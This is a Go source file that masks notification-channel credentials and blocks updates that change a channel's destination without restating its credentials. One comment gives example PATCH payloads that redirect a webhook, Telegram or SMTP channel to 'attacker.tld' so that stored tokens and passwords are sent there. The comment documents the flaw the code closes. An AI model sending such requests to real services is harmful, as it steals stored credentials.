package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix for masked values. When the API echoes credentials, it
// replaces the real content with a value carrying this prefix, and the update endpoint treats a
// value with this prefix as "keep the stored value unchanged".
//
// A prefix is used instead of an empty string or a fixed constant so a bit of identifying
// information can come along (see MaskedValue), letting users tell "which bot this is" without
// pasting the secret again.
const MaskedPrefix = "__masked__"

// MaskedValue produces a masked value:
//
//	"__masked__"              original too short, no hint given
//	"__masked__:…ab12cd"      last 6 characters of the original as an identifying hint
//
// Exposing only the last 6 characters is deliberate: the identifying part of a Webhook URL is
// at the end (e.g. the WeCom key, the Feishu bot id), while the prefix is the same for every bot
// and carries no identifying value. The last 6 characters are not enough to recover the
// credential but are enough for whoever configured it to recognize "that's my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e. unmodified after the API echoed it).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config with the channel's credential fields replaced by
// masked values.
//
// An unknown channel kind returns an empty map rather than the original config — better for
// the UI to show "config unavailable" than to echo back raw content that may contain credentials
// when the channel kind cannot be recognized. Non-credential fields are kept as-is so the UI can
// display them.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested structures such as headers are treated as one credential as a whole: deciding
		// per sub-key would require every channel to declare another set of "which sub-keys are
		// credentials" rules, which is far more complexity than it is worth.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the destination changed, but the caller did
// not state anything about the credential fields". It is returned instead of silently allowing
// or silently dropping the credentials; see PrepareConfigUpdate for why.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys with no explicit value
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "The destination (" + strings.Join(e.Changed, ", ") + ") has changed; re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + ") as well: provide new values, or explicitly leave them empty if credentials are no longer needed. " +
		"The old credentials are only valid for the old destination; keeping them would hand them to the new one."
}

// PrepareConfigUpdate merges channel config and handles the security-sensitive case of a
// "destination change".
//
// It replaces bare MergeConfig on the channel update path, closing a path that was verified to
// work in practice: the destination (where the message goes) and the credentials (which identity
// sends it) are two independent sets of fields, and MergeConfig keeps the stored value for any
// "unmentioned key". So anyone who can PATCH a channel could, by **changing only the destination
// and saying nothing about the credentials**, make the server send the real stored credentials
// to an endpoint they control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header goes out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<real token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → username and password handed over after STARTTLS
//
// This path is completely silent and does not depend on redirects (so refusing cross-host
// redirects does not stop it), and it directly defeats the goal of this package's masking —
// "credentials are never echoed to the browser".
//
// Rule: as soon as any destination key is changed to a new value, the caller must explicitly
// state a value for **every** credential key:
//   - a new value → use the new value
//   - an explicit empty string → the field no longer needs a credential (keeps clear semantics)
//   - echoing the masked value back / not mentioning the key at all → rejected
//
// The third case is rejected too because a "masked value" means exactly "keep the old
// credential", and the old credential is only valid for the old destination. This deliberately
// does not "automatically drop the credentials" — for optional credential fields (webhook
// headers, email password) that would silently turn into "auth is gone but the API returns
// 200", which is harder to debug than an error. Better to make the operator fill it in once more.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("channel kind %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// If a non-string credential value (e.g. webhook headers is an object) embeds the mask
	// literal, the caller has stuffed the "keep original" sentinel inside a structure. MergeConfig
	// only treats "a string with the prefix" as masked, so this shape would be stored as an
	// ordinary object — the literal "__masked__" actually lands in the database, and later auth
	// silently breaks with no error at all. Better to reject it.
	//
	// This check must come **first**: when the destination is unchanged we return early, so
	// placing it later would cover only the "destination changed" path (the first version put it
	// in the wrong place, and the tests caught it).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that really changed. A masked value means "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Destination unchanged: plain merge (masked values keep the original, empty strings
		// clear, everything else overwrites).
		return MergeConfig(stored, incoming), nil
	}

	// Destination changed: require an explicit value for every credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects submissions that embed the mask sentinel inside a
// non-string structure.
//
// Masking assumes "the whole value is a string". An object field like webhook headers can only
// be masked as a whole (written as the string "__masked__") or submitted as a whole; putting the
// sentinel inside the object neither expresses "keep unchanged" nor avoids being stored as a
// real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("field %s contains the mask marker %q: the field can only be left empty as a whole to keep the current value, or submitted as a whole with a new value; a mask placeholder cannot be embedded inside the structure",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares whether two config values are equivalent. Comparing via JSON
// serialization also handles type differences — the frontend submits the port as a number while
// the value read back from the database is a float64, so a direct == would misjudge.
//
// "Empty" must be normalized before comparing: an empty string and "key absent" are the same
// state in this config model, because MergeConfig treats an empty string as an explicit clear
// and deletes the key. Without normalization, an optional destination field that is always left
// empty (Telegram's base_url is the only such field: empty means the official endpoint) would
// go down this path —
//
//	stored as base_url:"" on creation  →  key deleted by MergeConfig on first save
//	→ on the second save incoming is "" and stored lacks the key, judged as "destination changed"
//	→ credential is masked → 400 "the destination has changed; re-enter the credential fields"
//
// and every save after that would fail unless the user pasted the Bot Token again, even though
// they changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue reports whether a config value is "empty".
// The definition must match MergeConfig's clear check (strings.TrimSpace(s) == ""); otherwise a
// gap opens where "MergeConfig thinks it should be deleted but sameConfigValue thinks it has a
// value".
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored, for updating channel config.
//
// Rules:
//   - keys in incoming whose value is masked → keep the stored value (the user did not change it)
//   - keys in incoming whose value is an empty string → treated as an explicit clear; the key is deleted
//   - all other keys → overwritten with the incoming value
//   - keys present in stored but not in incoming → kept (partial-update semantics)
//
// Whether an empty string means "clear" has to be decided explicitly: the frontend form submits
// unfilled fields as empty strings, and writing that as a real value would actually clear a field
// meant to be "left empty to keep the original". Explicit clearing was chosen because users have
// no other way to express clearing a wrongly set field (omitting the field could distinguish
// "not provided" from "provided empty", but the UI does not use that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unchanged, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
